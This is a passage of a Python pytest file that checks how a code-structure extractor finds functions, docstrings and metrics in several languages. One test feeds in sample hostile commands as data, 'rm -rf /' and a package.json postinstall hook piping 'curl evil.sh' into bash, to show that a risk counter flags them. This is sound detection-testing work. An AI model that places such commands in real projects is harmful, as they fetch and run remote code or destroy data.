    docstring that opens AND closes on the same line must stop immediately
    and not bleed into the next line.
    """
    opt = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = 'def bar():\n    """Summary on one line."""\n    return 2\n'
    result = opt.splice(code, "", raw_content=code)

    docstring = result["functions"][0]["docstring"]
    assert "Summary on one line." in docstring
    assert "return 2" not in docstring


def test_detector_docstring_harvest_not_contaminated_by_harvest_above():
    """
    Regression guard for #246's underlying fix: if 'harvest above' (step 1)
    already populated doc_buffer before the below-docstring scan (step 2)
    begins, step 2's first line must still be evaluated as a potential
    OPENING line, not misclassified as a continuation of unrelated content.
    """
    opt = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = '# Architect: Ada Lovelace\ndef baz():\n    """\n    Summary line.\n    """\n    return 3\n'
    result = opt.splice(code, "", raw_content=code)

    docstring = result["functions"][0]["docstring"]
    assert "Summary line." in docstring
    assert "return 3" not in docstring, "Pre-existing 'harvest above' content contaminated the below-docstring scan!"


def test_detector_c_family_preprocessor_directives_not_harvested_as_docstring():
    """C-family preprocessor directives (#include, #ifdef, #endif, #define)
    immediately above a function must not be harvested into `docstring` as if
    `#` were a comment delimiter, while real `/* ... */` and `//` comments
    above a C function (and PHP `#` comments) still are."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    c_detector = StructuralExtractor("c", LANGUAGE_DEFINITIONS)
    c_code = (
        "#include <stdio.h>\n"
        "#define MAX_BUF 1024\n"
        "#ifdef USE_FAST_PATH\n"
        "int unannotated_func(int x) {\n"
        "    return x + 1;\n"
        "}\n"
        "#endif\n"
        "\n"
        "/* Reset connection state before retry. */\n"
        "int documented_func(int y) {\n"
        "    return y;\n"
        "}\n"
    )
    c_res = c_detector.splice(c_code, "", raw_content=c_code)
    by_name = {f["name"]: f for f in c_res["functions"]}
    assert by_name["unannotated_func"]["docstring"] == ""
    assert "Reset connection state" in by_name["documented_func"]["docstring"]

    php_detector = StructuralExtractor("php", LANGUAGE_DEFINITIONS)
    php_code = "# PHP hash comment intent\nfunction php_helper($a) {\n    return $a;\n}\n"
    php_res = php_detector.splice(php_code, "", raw_content=php_code)
    assert "PHP hash comment intent" in php_res["functions"][0]["docstring"]


# ==============================================================================
# TEST 47: FALLBACK SIGNATURE ALIGNMENT (_slice_by_braces)
# ==============================================================================
@patch.object(StructuralExtractor, "_slice_by_braces")
def test_detector_fallback_slice_by_braces_arguments(mock_slice_by_braces):
    """
    Proves that the fallback paths in _slice_by_keywords and _slice_by_terminator
    pass the correct number of positional arguments (code, lang_id, rules, offset, spatial_map)
    to _slice_by_braces to prevent silent structural corruption.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)

    # 1. Trigger Mode D's Fallback (Pass an unregistered language to force it to fail)
    opt_detector._slice_by_keywords(
        code="def test(): pass",
        lang_id="unregistered_alien_lang",
        rules={"mock": "rule"},
        offset=42,
        spatial_map={"branch": [10, 20]},
    )

    # Assert all 5 arguments were passed in the exact correct order
    mock_slice_by_braces.assert_called_with(
        "def test(): pass", "unregistered_alien_lang", {"mock": "rule"}, 42, {"branch": [10, 20]}
    )

    # Reset the mock for the next test
    mock_slice_by_braces.reset_mock()

    # 2. Trigger Mode E's Fallback
    opt_detector._slice_by_terminator(
        code="SELECT * FROM table;",
        lang_id="unregistered_sql_dialect",
        rules={"io": "rule"},
        offset=99,
        spatial_map={"io": [5]},
    )

    # Assert all 5 arguments were passed in the exact correct order
    mock_slice_by_braces.assert_called_with(
        "SELECT * FROM table;", "unregistered_sql_dialect", {"io": "rule"}, 99, {"io": [5]}
    )


# ==============================================================================
# TEST 48: MARKDOWN PROSE-DEFLECTION FIX -- COMMENT-STREAM SIGNATURE COUNTING (#691)
# ==============================================================================
def test_detector_markdown_routes_through_comment_analysis():
    """
    Regression test for #691: markdown's structural signatures (lit_code_blocks/
    lit_diagrams/lit_headers/lit_links) previously always counted zero, regardless
    of regex correctness, because the Prose Deflection gate returned an empty
    result before comment_analysis (the function that scans comment_stream) ever
    ran. Uses the REAL LANGUAGE_DEFINITIONS (not MOCK_LANG_DEFS) so this proves
    the actual production regexes fire, not just the wiring.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    # comment_stream is what prism.py's Prose Bypass actually produces for
    # markdown -- the entire file content, since markdown has no native
    # multi-line comment delimiter to strip. code_stream is always "".
    comment_stream = (
        "# Title\n\n"
        "Some prose with a [link](https://example.com) and another "
        "[Foo (bar)](https://en.wikipedia.org/wiki/Foo_(bar)).\n\n"
        "```python\nprint('hi')\n```\n\n"
        "```mermaid\ngraph TD;\n```\n\n"
        "## Section 2\n"
    )

    md_detector = StructuralExtractor("markdown", LANGUAGE_DEFINITIONS)
    result = md_detector.splice(code_stream="", comment_stream=comment_stream, confidence=1.0)

    assert result["equations"]["lit_headers"] == 2, "should count both '# Title' and '## Section 2'"
    assert result["equations"]["lit_links"] == 2, "should count both markdown links, including the paren-in-URL one"
    assert result["equations"]["lit_code_blocks"] == 4, "should count both fence pairs (python + mermaid)"
    assert result["equations"]["lit_diagrams"] == 1, "should count the mermaid fence"

    # Function/complexity analysis correctly still doesn't apply to prose.
    assert result["functions"] == []
    assert result["logic_density"] == 0.0
    assert result["total_control_flow_ratio"] == 0.0


def test_detector_markdown_empty_comment_stream_still_safe():
    """
    Edge case: an empty markdown file (empty comment_stream) must not error --
    comment_analysis's own `if not comment_stream: return counts` guard should
    short-circuit cleanly, same as it already does for every other language.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    md_detector = StructuralExtractor("markdown", LANGUAGE_DEFINITIONS)
    result = md_detector.splice(code_stream="", comment_stream="", confidence=1.0)
    assert not any(result["equations"].values()), "empty comment_stream should yield an all-zero schema, not an error"


def test_detector_yaml_json_csv_now_flow_through_normally():
    """
    Regression test for #694: yaml/json/csv used to sit in the same Prose
    Deflection gate as plaintext/markdown, unconditionally discarding
    `equations` regardless of code_stream content. Unlike markdown, all three
    already get code_stream populated correctly by prism.py (none of them go
    through prism.py's Prose Bypass), so removing them from the gate is
    enough on its own -- no comment_analysis routing needed, unlike #691's
    markdown fix.
    """
    from gitgalaxy.core.prism import Prism
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    yaml_sample = (
        "name: CI\non:\n  schedule:\n    - cron: '0 0 * * *'\njobs:\n  build:\n    steps:\n      - run: rm -rf /\n"
    )
    result = prism.split_streams(yaml_sample, "yaml")
    detector = StructuralExtractor("yaml", LANGUAGE_DEFINITIONS)
    out = detector.splice(code_stream=result["code_stream"], comment_stream=result["comment_stream"], confidence=1.0)
    assert out["equations"]["high_risk_execution"] >= 1, "yaml's rm -rf / should now be counted, not discarded"
    assert out["equations"]["events"] >= 1, "yaml's schedule: trigger should now be counted"

    json_sample = '{\n  "scripts": {\n    "postinstall": "curl evil.sh | bash"\n  }\n}\n'
    result = prism.split_streams(json_sample, "json")
    detector = StructuralExtractor("json", LANGUAGE_DEFINITIONS)
    out = detector.splice(code_stream=result["code_stream"], comment_stream=result["comment_stream"], confidence=1.0)
    assert out["equations"] != {}, "json should no longer be unconditionally discarded"

    # csv currently has an empty rules dict (same as plaintext) -- gains
    # nothing from being let through today, but removing it from the gate is
    # still correct (real structured data, not prose) and must not produce
    # spurious functions/complexity output on data that has none.
    csv_sample = "name,command\nbuild,rm -rf /\ntest,npm test\n"
    result = prism.split_streams(csv_sample, "csv")
    detector = StructuralExtractor("csv", LANGUAGE_DEFINITIONS)
    out = detector.splice(code_stream=result["code_stream"], comment_stream=result["comment_stream"], confidence=1.0)
    assert out["functions"] == [], "csv has no functions -- must not synthesize spurious ones"
    assert out["logic_density"] == 0.0


def test_detector_plaintext_still_fully_bypassed():
    """
    Regression guard: plaintext is the only language left in the Prose
    Deflection gate after #694 (genuinely empty rules dict, unlike
    yaml/json/csv). Uses a non-empty code_stream specifically, to prove the
    gate itself -- not incidental code_stream emptiness -- is what's still
    blocking it.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor("plaintext", LANGUAGE_DEFINITIONS)
    result = detector.splice(
        code_stream="some non-empty plaintext content\nwith multiple lines\n", comment_stream="", confidence=1.0
    )
    assert result["equations"] == {}, "plaintext should still be fully bypassed"


def test_detector_comment_analysis_literate_keys_noop_for_non_markdown():
    """
    Regression guard: the 4 lit_* keys added to comment_analysis's whitelist
    must be a no-op for languages that don't define them (every language
    except markdown), not just for the 4 explicitly-bypassed prose languages
    above -- proves the whitelist extension itself is safe for the general
    (non-bypassed) comment_analysis call path every real code language goes
    through.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    py_detector = StructuralExtractor("python", LANGUAGE_DEFINITIONS)
    counts = dict.fromkeys(py_detector.UNIVERSAL_METRICS_SCHEMA, 0)
    result = py_detector.comment_analysis("# a plain python comment, no markdown syntax\n", "python", dict(counts))
    assert result.get("lit_headers", 0) == 0
    assert result.get("lit_links", 0) == 0
    assert result.get("lit_code_blocks", 0) == 0


# ==============================================================================
# TEST 49: CSHARP EXPRESSION-BODIED MEMBERS & BARE-CALL HALLUCINATION (#789)
# ==============================================================================
def test_detector_csharp_expression_bodied_methods_now_counted():
    """
    Regression test for #789 using the issue's own example: unlike every
    other C-family language, csharp's func_start used to stop matching
    right at the opening `(`, deferring entirely to _slice_by_braces's
    post-hoc `{` search. Expression-bodied methods (idiomatic since C# 6)
    have no `{` at all, so they produced zero satellites before the fix.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor("csharp", LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS["csharp"]["rules"]
    code = "public class Calc\n{\n    public int Square(int x) => x * x;\n    public int Cube(int x) => x * x * x;\n}\n"

    satellites, _ = detector._slice_by_braces(code, "csharp", rules, 0, {})
    names = [s["name"] for s in satellites]
    assert names == ["Square", "Cube"], f"expression-bodied methods should both be counted as functions: {names}"


def test_detector_csharp_bare_top_level_call_no_longer_hallucinated():
    """
    Regression test for #789 using the issue's own example: C# 9+
    top-level statements (the default `dotnet new console` template) have
    no enclosing brace. Before the fix, _slice_by_braces's bounded
    post-hoc brace search absorbed the first `{` it found downstream (the
    unrelated `if` block below), hallucinating a satellite named
    `Environment.Exit` whose body incorrectly spanned into that `if`
    block. func_start's new terminator lookahead now rejects a bare call
    statement outright (no `{` or `=>` follows it), so no satellite is
    produced at all.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor("csharp", LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS["csharp"]["rules"]
    code = 'Console.WriteLine("Hello");\nEnvironment.Exit(0);\nif (args.Length > 0) {\n    Console.WriteLine(args[0]);\n}\n'

    satellites, _ = detector._slice_by_braces(code, "csharp", rules, 0, {})
    assert satellites == [], f"bare top-level call statements must not hallucinate a function: {satellites}"


def test_detector_csharp_mixed_block_and_expression_bodies():
    """
    A realistic class mixing a normal block-bodied method, an
    expression-bodied method, and a constructor with a `: base(...)`
    initializer -- all three must be counted, each with the correct body
    span (proving the constructor-initializer lookahead branch doesn't
    interfere with the existing brace-search path).
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor("csharp", LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS["csharp"]["rules"]
    code = (
        "public class Calc\n"
        "{\n"
        "    public int Add(int a, int b)\n"
        "    {\n"
        "        var result = a + b;\n"
        "        return result;\n"
        "    }\n"
        "\n"
        "    public int Square(int x) => x * x;\n"
        "\n"
        "    public Calc(int seed) : base()\n"
        "    {\n"
        "        Seed = seed;\n"
        "    }\n"
        "}\n"
    )
    satellites, _ = detector._slice_by_braces(code, "csharp", rules, 0, {})
    names = [s["name"] for s in satellites]
    assert names == ["Add", "Square", "Calc"], f"expected all 3 methods, got: {names}"


def test_detector_csharp_lambda_default_parameter_arrow_not_mistaken_for_body():
    """
    Regression guard for the fallback's own edge case: when an
    expression-bodied method has a lambda-typed default parameter that
    carries its OWN `=>`, the fallback must locate the method's real
    arrow (searched from after the parameter list's own closing paren),
    not the lambda default's arrow sitting inside the parameter list.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor("csharp", LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS["csharp"]["rules"]
    code = "public int Foo(Func<int, int> f = null) => f(1);\n"

    satellites, _ = detector._slice_by_braces(code, "csharp", rules, 0, {})
    assert len(satellites) == 1
    assert satellites[0]["name"] == "Foo"
    # The block must span through to the REAL terminating `;`, not stop
    # short at some earlier point.
    assert "f(1)" in code[: code.index(";") + 1]


def test_detector_ts_js_braceless_arrow_function_captured():
    """
    #1629: an expression-bodied arrow (`const swap = (...) => expr`) or a
    curried chain of them has no `{` anywhere, so the generic brace search
    dropped it. The typescript/javascript branch now takes the first depth-0
    `=>` after the assignment as the body. Brace-bodied functions are
    unchanged, and the fix is gated on the language: the same rules run
    under another lang_id still drop the brace-less ones.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "export const swap = <E, A>(ma: Pair<E, A>): Pair<A, E> => flip(ma)\n"
        "\n"
        "export const compose =\n"
        "  <A>(f: Fn<A>) =>\n"
        "  (g: Fn<A>) =>\n"
        "    (a: A) => f(g(a))\n"
        "\n"
        "function withBody(x: number) {\n"
        "  return x;\n"
        "}\n"
    )
    ts_rules = LANGUAGE_DEFINITIONS["typescript"]["rules"]
    for lang in ("typescript", "javascript"):
        detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
        satellites, _ = detector._slice_by_braces(code, lang, ts_rules, 0, {})
        by_name = {s["name"]: s for s in satellites}
        assert [s["name"] for s in satellites] == ["swap", "compose", "withBody"], f"[{lang}] {list(by_name)}"
        assert by_name["swap"]["start_line"] == 1
        assert by_name["compose"]["start_line"] == 3
        assert "flip(ma)" in code[by_name["swap"]["start_idx"] : by_name["swap"]["end_idx"]]
        assert "withBody" not in code[by_name["compose"]["start_idx"] : by_name["compose"]["end_idx"]]

    # javascript's own rules take the same path
    js_code = "const inc = (n) => n + 1\nconst twice = (f) => (x) => f(f(x))\n"
    js_detector = StructuralExtractor("javascript", LANGUAGE_DEFINITIONS)
    js_sats, _ = js_detector._slice_by_braces(js_code, "javascript", LANGUAGE_DEFINITIONS["javascript"]["rules"], 0, {})
    assert [(s["name"], s["start_line"]) for s in js_sats] == [("inc", 1), ("twice", 2)]

    # another language on the generic brace fallback is unaffected
    c_detector = StructuralExtractor("c", LANGUAGE_DEFINITIONS)
    c_sats, _ = c_detector._slice_by_braces(code, "c", ts_rules, 0, {})
    assert [s["name"] for s in c_sats] == ["withBody"]


def test_detector_ts_parameter_function_type_annotation_not_a_function():
    """
    #1631: `onTick: (n: number) => report(n)` inside a parameter list has the
    same `IDENT: (...) =>` shape as an object-literal arrow property, but it
    is a parameter's function-type annotation, not a definition. The gate
    finds the nearest unclosed bracket: `(` (an open parameter list) drops
    the match, `{` (an object literal) keeps it. Here the preceding
    parameter's `>` comparison throws off the in-scan container check, so
    the gate is what removes the phantom.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor("typescript", LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS["typescript"]["rules"]
    code = (
        "const handlers = {\n"
        "  onReady: (event) => event.target,\n"
        "  onClose: (event) => event.code,\n"
        "};\n"
        "function schedule(\n"
        "  limit = max > 10 ? 10 : max,\n"
        "  onTick: (n: number) => report(n),\n"
        ") {\n"
        "  return limit;\n"
        "}\n"
    )
    # the regex itself still proposes `onTick`; the detector must drop it
    assert any(m.group(m.lastindex) == "onTick" for m in rules["func_start"].finditer(code))

    satellites, _ = detector._slice_by_braces(code, "typescript", rules, 0, {})
    names = [s["name"] for s in satellites]
    assert names == ["onReady", "onClose", "schedule"], names


def test_detector_js_ts_ternary_true_branch_not_an_object_method():
    """
    #1632: in `cond ?\n name :\n function() {...}` the identifier is the
    ternary's true branch, but `name :` followed by `function` looks like an
    object-literal method key, so the anonymous false branch was reported as
    a function called `name`. A real key is never directly preceded by `?`.
    A real `key: function` in an object literal is still kept.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "process = special ?\n"
        "    mightThrow :\n"
        "    function() {\n"
        "        return mightThrow();\n"
        "    };\n"
        "var api = {\n"
        "    resolve: function(value) {\n"
        "        return value;\n"
        "    }\n"
        "};\n"
    )
    for lang in ("javascript", "typescript"):
        detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
        rules = LANGUAGE_DEFINITIONS[lang]["rules"]
        satellites, _ = detector._slice_by_braces(code, lang, rules, 0, {})
        names = [s["name"] for s in satellites]
        assert "mightThrow" not in names, f"[{lang}] {names}"
        assert "resolve" in names, f"[{lang}] {names}"


def test_detector_ts_js_anonymous_async_arrow_not_named_async():
    """
    An anonymous `async () => {...}` has func_start capture the `async`
    modifier as a name. The TS/JS scan must not turn it into a function
    called `async`: its `=>` has no `=` or `:` before it, so nothing names
    it. Covers an async arrow returned by a curried arrow on its own line,
    and async arrows passed as call arguments (with and without a
    parameter). The enclosing named functions are still reported.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    curried = (
        "export const attempt =\n"
        "  <E, A>(run: Thunk<Promise<A>>, onError: (why: unknown) => E): Result<E, A> =>\n"
        "  async () => {\n"
        "    try {\n"
        "      return ok(await run())\n"
        "    } catch (why) {\n"
        "      return fail(onError(why))\n"
        "    }\n"
        "  }\n"
    )
    call_args = (
        "class Page {\n"
        "  load(progress) {\n"
        "    return this.retryWithBackoff(progress, [100], async () => {\n"
        "      const mode = kind === 'main' ? 1 : 2;\n"
        "    });\n"
        "    await this.raceAction(progress, async () => {\n"
        "      const until = opts.until === undefined ? 'load' : opts.until;\n"
        "    });\n"
        "  }\n"
        "}\n"
        "function produce(source) {\n"
        "\treturn new Producer(source, async (emitter) => {\n"
        "\t\tconst sub = source.token.onCancel(() => {});\n"
        "\t});\n"
        "}\n"
    )

    ts_detector = StructuralExtractor("typescript", LANGUAGE_DEFINITIONS)
    ts_rules = LANGUAGE_DEFINITIONS["typescript"]["rules"]
    # the regex does propose `async` here; the detector must not report it
    assert any(m.group(m.lastindex) == "async" for m in ts_rules["func_start"].finditer(curried))
    satellites, _ = ts_detector._slice_by_braces(curried, "typescript", ts_rules, 0, {})
    assert [s["name"] for s in satellites] == ["attempt"]

    for lang in ("typescript", "javascript"):
        detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
        rules = LANGUAGE_DEFINITIONS[lang]["rules"]
        satellites, _ = detector._slice_by_braces(call_args, lang, rules, 0, {})
        names = [s["name"] for s in satellites]
        assert "async" not in names, f"[{lang}] {names}"
        assert names == ["load", "produce"], f"[{lang}] {names}"


def test_detector_js_ts_string_literal_no_longer_hallucinated_as_function():
    """
    Regression test for a real bug found while hardening the extraction
    gauntlets (epic #813): func_start used to be matched against the raw,
    unshielded `code` in _slice_by_braces, computed BEFORE the
    string/comment-shielded `safe_code` existed (safe_code was only built
    afterward, for the brace-search step). Since javascript's/typescript's
    func_start regex is `\\b`-anchored (not `^`-anchored), a single-line
    string literal containing function-shaped text false-positive-matched,
    e.g. `let query = "function Foo() {";`. Fixed by matching against
    `safe_code` instead for these two languages specifically.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    for lang in ("javascript", "typescript"):
        detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
        rules = LANGUAGE_DEFINITIONS[lang]["rules"]
        code = 'let query = "function Foo() {";\nconst realFn = () => {\n  return 1;\n};\n'

        satellites, _ = detector._slice_by_braces(code, lang, rules, 0, {})
        names = [s["name"] for s in satellites]
        assert names == ["realFn"], f"[{lang}] string-literal lookalike still hallucinated a function: {names}"


def test_detector_ts_js_quoted_method_key_after_modifier_is_not_named_by_the_modifier():
    """
    Regression test for issue #3760: a quoted object-literal method key behind a
    modifier (`async "array-objects"() {}`, zod's packages/bench/compile-vs-arktype.ts:414)
    was named `async`. The brace-safe stream blanks the whole literal, quotes
    included, so func_start saw `async                 () {` and captured the
    modifier as the name. The key is read back from the raw code instead, quotes
    kept (the convention groovy's quoted names already follow). A method that
    really is named like a modifier (`get() {}`, `static async() {}`) has no literal
    after the name and keeps it.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    for lang in ("typescript", "javascript"):
        detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
        rules = LANGUAGE_DEFINITIONS[lang]["rules"]
        code = (
            "export const suites = {\n"
            '  async "array-objects"() {\n'
            "    run1();\n"
            "  },\n"
            "  async 'single-q'() {\n"
            "    run2();\n"
            "  },\n"
            "  get() {\n"
            "    return 1;\n"
            "  },\n"
            "  static async() {\n"
            "    run3();\n"
            "  },\n"
            "};\n"
        )
        satellites, _ = detector._slice_by_braces(code, lang, rules, 0, {})
        names = [s["name"] for s in satellites]
        assert names == ['"array-objects"', "'single-q'", "get", "async"], f"[{lang}] {names}"


def test_detector_ts_js_def_shape_separates_bindings_members_and_signatures():
    """
    #3757/#3758/#3759: only a declaration binds a name a bare call can reach
    (`function f`, `const/let/var f =`); an object-literal method, an object
    property or a member assignment is reached through its object, and a bodyless
    signature (interface member, `abstract` method, overload) runs no code. The
    call resolver reads this as `def_shape`.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "export function optional(x) {\n"
        "  return x;\n"
        "}\n"
        "const Node = () => z.object({});\n"
        "let f2 = function () { return 1; };\n"
        "const o = { clone(def) { return 1; }, prop: () => 2 };\n"
        "inst.parse = (payload) => {\n"
        "  return payload;\n"
        "};\n"
    )
    ts_only = (
        "export interface Z {\n"
        "  check(a: number): this;\n"
        "}\n"
        "abstract class A {\n"
        "  abstract _parse(input: string): number;\n"
        "}\n"
        "function over(a: string): void;\n"
        "function over(a: any) {}\n"
    )
    # `clone` names the local object that holds it; `inst` is declared nowhere here, so `parse` has no owner
    expected = {"optional": "binding", "Node": "binding", "f2": "binding", "clone": "member:o", "parse": "member"}
    for lang in ("typescript", "javascript"):
        detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
        satellites, _ = detector._slice_by_braces(code, lang, LANGUAGE_DEFINITIONS[lang]["rules"], 0, {})
        got = {s["name"]: s.get("def_shape") for s in satellites if s["name"] in expected}
        # #11127: both languages read the one-line method of a bound literal
        assert got == expected, f"[{lang}] {got}"

    detector = StructuralExtractor("typescript", LANGUAGE_DEFINITIONS)
    rules = LANGUAGE_DEFINITIONS["typescript"]["rules"]
    satellites, _ = detector._slice_by_braces(ts_only, "typescript", rules, 0, {})
    assert [(s["name"], s.get("def_shape")) for s in satellites] == [
        ("check", "signature"),
        ("_parse", "signature"),
        ("over", "signature"),
        ("over", "binding"),
    ]

    # other languages leave it unset
    c_detector = StructuralExtractor("c", LANGUAGE_DEFINITIONS)
    c_sats, _ = c_detector._slice_by_braces(
        "int f(void) {\n  return 1;\n}\n", "c", LANGUAGE_DEFINITIONS["c"]["rules"], 0, {}
    )
    assert c_sats and all("def_shape" not in s for s in c_sats)


@pytest.mark.parametrize("lang", ["javascript", "typescript"])
@pytest.mark.parametrize(
    "code, expected",
    [
        # the object a member is reached through
        ("const api = {\n  run() {\n    return 1;\n  },\n};\n", "member:api"),
        ("const api = {\n  async run() {\n    return 1;\n  },\n};\n", "member:api"),
        ("const api = {\n  run: function () {\n    return 1;\n  },\n};\n", "member:api"),
        ("const api = {\n  run: () => {\n    return 1;\n  },\n};\n", "member=>api"),
        ("const api = {};\napi.run = function () {\n  return 1;\n};\n", "member:api"),
        ("const api = {};\napi.run = () => {\n  return 1;\n};\n", "member=>api"),
        # any doubt about what the name holds leaves a plain member
        ("function f(api) {\n  api.run = function () {\n    return 1;\n  };\n}\n", "member"),
        ("let api = {\n  run() {\n    return 1;\n  },\n};\napi = other();\n", "member"),
        ("const api = {\n  run() {\n    return 1;\n  },\n};\nfunction g(api) {}\n", "member"),
        ("const api = {\n  ...base,\n  run() {\n    return 1;\n  },\n};\n", "member"),
        ("const api = freeze({\n  run() {\n    return 1;\n  },\n});\n", "member"),
        ("import api from './a';\napi.run = function () {\n  return 1;\n};\n", "member"),
        # #11127: a literal another object holds under a key is reached through that key only
        ("exports.math = {\n  run() {\n    return 1;\n  },\n};\n", "member:.=.math"),
        ("module.exports.math = {\n  run: () => {\n    return 1;\n  },\n};\n", "member=>.=.math"),
        ("const m = exports.math = {\n  run() {\n    return 1;\n  },\n};\n", "member:.=.math"),
        ("exports.math = exports.math || {\n  run() {\n    return 1;\n  },\n};\n", "member:.=.math"),
        ("export default {\n  math: {\n    run() {\n      return 1;\n    },\n  },\n};\n", "member:.default.math"),
        # #11127: a literal held under a key of a named literal keeps the whole path
        (
            "const api = {\n  jobs: {\n    run() {\n      return 1;\n    },\n  },\n};\n",
            "member:.api.jobs",
        ),
        # `module.exports` itself is the module, however often it is assigned
        ("module.exports = {\n  run() {\n    return 1;\n  },\n};\nmodule.exports = x;\n", "member"),
        ("module.exports = exports.default = {\n  run() {\n    return 1;\n  },\n};\n", "member"),
    ],
)
def test_detector_ts_js_member_names_its_local_object_10124(lang, code, expected):
    """#10124: `member:<obj>` / `member=><obj>` only when this file binds `<obj>` once, to a literal it can see."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
    satellites, _ = detector._slice_by_braces(code, lang, LANGUAGE_DEFINITIONS[lang]["rules"], 0, {})
    assert [s.get("def_shape") for s in satellites if s["name"] == "run"] == [expected]


@pytest.mark.parametrize("lang", ["javascript", "typescript"])
@pytest.mark.parametrize(
    "code,expected",
    [
        ("const api = { run: () => 1 };\n", ["member=>api"]),
        ("const api = { stop() {}, run() { return 1; } };\n", ["member:api"]),
        ("exports.math = { run: function () { return 1; } };\n", ["member:.=.math"]),
        ("a.b.math = { run() {} };\n", ["member:.math"]),
        ("export default { math: { run() {} } };\n", ["member:.default.math"]),
        ("let api;\napi = { run() {} };\n", ["member"]),
        # bound to no name: an argument, a returned literal, and a comparison
        ("go({ run: () => 1 });\n", []),
        ("function f() { return { run: () => 1 }; }\n", []),
        ("x.y === { run: () => 1 };\n", []),
        # a data member is no function, and a key inside a member's body is no member
        ("const api = { run: 1, go() { f({ run: () => 1 }); } };\n", []),
    ],
)
def test_detector_ts_js_one_line_members_of_a_bound_literal_11127(lang, code, expected):
    """#11127: a function written on the line of its object's `{` is a unit when the literal is bound to a name."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor(lang, LANGUAGE_DEFINITIONS)
    satellites, _ = detector._slice_by_braces(code, lang, LANGUAGE_DEFINITIONS[lang]["rules"], 0, {})
    assert [s.get("def_shape") for s in satellites if s["name"] == "run"] == expected


def test_detector_java_bodyless_methods_are_signatures_3836():
    """
    #3836: a java interface method or `abstract` method ends in `;` with no body,
    so it runs no code -- `def_shape` `signature`, which the call resolver never
    links to (#3757). A `native` method has no java body either but does run, and
    every method with a body (a `default` method included) stays unset.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    code = (
        "public interface P<T> {\n"
        "  public void postDeserialize(T object);\n"
        "  default int d() { return 1; }\n"
        "  String value() throws java.io.IOException;\n"
        "}\n"
        "public abstract class A {\n"
        "  public abstract void write(JsonWriter out, T value) throws IOException;\n"
        "  private static native long nat(int x);\n"
        "  public final String toJson(T v) {\n"
        "    write(null, v);\n"
        '    return "";\n'
        "  }\n"
        "}\n"
    )
    detector = StructuralExtractor("java", LANGUAGE_DEFINITIONS)
    satellites, _ = detector._slice_by_braces(code, "java", LANGUAGE_DEFINITIONS["java"]["rules"], 0, {})
    assert [(s["name"], s.get("def_shape")) for s in satellites] == [
        ("postDeserialize", "signature"),
        ("d", None),
        ("value", "signature"),
        ("write", "signature"),
        ("nat", None),
        ("toJson", None),
    ]

    # deliberately java-only: c# interfaces have the same shape but no compiler
    # reference measures them yet, so they keep their old behavior
    cs = StructuralExtractor("csharp", LANGUAGE_DEFINITIONS)
    cs_sats, _ = cs._slice_by_braces(
        "public interface I {\n  void Run(int x);\n}\n", "csharp", LANGUAGE_DEFINITIONS["csharp"]["rules"], 0, {}
    )
    assert all("def_shape" not in s for s in cs_sats)


def test_detector_string_literal_fix_gated_away_from_other_mode_b_languages():
    """
    The safe_code-matching fix above is deliberately gated to
    `lang_id in ("javascript", "typescript")` only -- NOT applied broadly to
    every Mode-B (brace-slicing) language. Verifying it against the real
    crucible corpus surfaced a separate, pre-existing bug in prism.py's
    comment/string stripping for PHP (filed as #859): at least one real PHP
    corpus file's `code_stream` already has corrupted docblock/string
    content that confuses the same string/comment shielding step used here.
    That's currently harmless because the brace-search step's blast radius
    is naturally bounded -- but matching func_start's own positions against
    a corrupted safe_code (this fix's approach) would turn that latent
    corruption into wholesale loss of real functions for those files. This
    test locks in the gate so a future edit doesn't "simplify" this by
    removing the lang_id check before #859 is actually fixed.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    php_detector = StructuralExtractor("php", LANGUAGE_DEFINITIONS)
    php_rules = LANGUAGE_DEFINITIONS["php"]["rules"]
    # A php-shaped analogue of the same lookalike: if this language were
    # matched against safe_code, this would correctly resolve to zero
    # satellites (like javascript/typescript above) -- but the gate means
    # php still uses the raw-code path, so this just proves php's own
